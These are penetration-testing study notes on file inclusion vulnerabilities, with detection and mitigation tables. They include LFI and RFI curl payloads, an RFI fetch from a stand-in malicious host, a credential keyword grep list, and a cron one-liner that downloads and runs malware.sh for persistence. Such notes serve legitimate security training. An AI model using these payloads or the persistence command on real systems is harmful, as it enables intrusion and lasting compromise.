```markdown
---
tags:
  - cpts
  - penetration-testing
  - file-inclusion
date: "2023-11-08"
status: complete
difficulty: intermediate
---

# File Inclusion Module

> **🎯 Objective:** Understand and exploit various forms of file inclusion vulnerabilities.

---

## 📋 Overview

This module covers nine specialized guides ranging from basic LFI (Local File Inclusion) to advanced bypasses, PHP wrappers, RFI (Remote File Inclusion), file upload, log poisoning, automated tools, prevention techniques, and skills assessment.

**Key Concepts:**
- Local File Inclusion
- Remote File Inclusion
- PHP Wrappers
- File Upload Vulnerabilities
- Log Poisoning Techniques

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV -p80,443 <target_ip>
```

### Service-Specific Enumeration
```bash
curl http://<target_ip>/index.php?page=../../../../etc/passwd%00
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `config.php` / `wp-config.php` | Database connection strings |
| `htaccess.txt` / `.htpasswd` | Authentication credentials |
| `phpinfo.php` | PHP configuration details |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| LFI via PHP include() function | Information Disclosure | High |
| RFI with URL parameter injection | Remote Code Execution | Critical |
| Insecure file upload directory | Arbitrary File Upload | Medium |
| Log poisoning to inject malicious code | Remote Code Execution | High |

### Misconfiguration Checklist
- [ ] Unsanitized user input in PHP include() or require()
- [ ] Missing server-side validation for uploaded files
- [ ] Weak permissions on sensitive directories (e.g., `/var/www/html`)
- [ ] Insecure configuration settings allowing RFI

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Basic LFI
```bash
curl http://<target_ip>/index.php?page=../../../../etc/passwd%00
```

### Attack Vector 2: PHP Wrappers
```bash
curl http://<target_ip>/index.php?page=file:///etc/passwd
```

### Attack Vector 3: RFI with URL Parameter Injection
```bash
curl http://<target_ip>/index.php?page=http://malicious-site.com/malware.txt
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
find / -type f -perm -u=s -exec file {} \; 2>/dev/null
```

### Persistence & Lateral Movement
```bash
crontab -e
echo "* * * * * wget http://malicious-site.com/malware.sh -O /tmp/malware.sh && chmod +x /tmp/malware.sh && /tmp/malware.sh" | crontab -
```

---

## 🗺️ Exam Mental Model

```text
File Inclusion -> LFI/RFI -> PHP Wrappers -> File Uploads -> Log Poisoning -> Automated Tools -> Prevention Techniques -> Skills Assessment
```

> [!SUCCESS] File Inclusion Rule of Thumb
> Always validate and sanitize user input to prevent file inclusion vulnerabilities.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| LFI via PHP include() function | Monitor for unusual file access patterns | Sanitize and validate all user inputs |
| RFI with URL parameter injection | Use web application firewalls (WAF) | Disable remote includes in php.ini |
| Insecure file upload directory | Implement strict file type validation | Restrict write permissions on sensitive directories |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Sanitize and validate all user inputs to prevent LFI/RFI.
> 2. Use PHP wrappers carefully and restrict their usage.
> 3. Implement strict file type validation for uploads.

---

## 🔗 Related Topics

- [[Web Application Security]]
- [[PHP Vulnerabilities]]
- [[File Upload Exploits]]

---

## 🧪 Practice

- [ ] HTB Room: File Inclusion
- [ ] CTF Challenge: LFI RCE
- [ ] Reproduce exploit manually without tools
```